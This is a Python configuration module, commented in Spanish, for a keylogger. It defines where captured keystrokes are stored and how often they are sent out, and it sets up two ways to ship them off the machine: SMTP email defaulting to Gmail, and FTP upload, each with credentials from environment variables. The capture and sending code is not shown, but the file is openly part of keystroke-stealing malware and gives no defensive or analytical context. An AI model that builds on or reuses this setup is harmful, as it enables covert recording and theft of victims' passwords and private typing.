import os

# Ruta del archivo de log (configurable via variable de entorno)
LOG_FILE = os.environ.get(
    'KEYLOG_FILE',
    os.path.join(os.path.expanduser('~'), 'keylog.txt')
)

# Intervalo en segundos entre cada envío de logs
SEND_INTERVAL = int(os.environ.get('KEYLOG_INTERVAL', 60))

# Configuración correo
EMAIL_ENABLED = os.environ.get('EMAIL_ENABLED', 'false').lower() == 'true'
EMAIL_ADDRESS = os.environ.get('EMAIL_ADDRESS', '')
EMAIL_PASSWORD = os.environ.get('EMAIL_PASSWORD', '')
SMTP_SERVER    = os.environ.get('SMTP_SERVER', 'smtp.gmail.com')
SMTP_PORT      = int(os.environ.get('SMTP_PORT', 587))
TO_EMAIL       = os.environ.get('TO_EMAIL', EMAIL_ADDRESS)

# Configuración FTP
FTP_ENABLED = os.environ.get('FTP_ENABLED', 'false').lower() == 'true'
FTP_SERVER  = os.environ.get('FTP_SERVER', '')
FTP_USER    = os.environ.get('FTP_USER', '')
FTP_PASS    = os.environ.get('FTP_PASS', '')
FTP_PATH    = os.environ.get('FTP_PATH', '/')
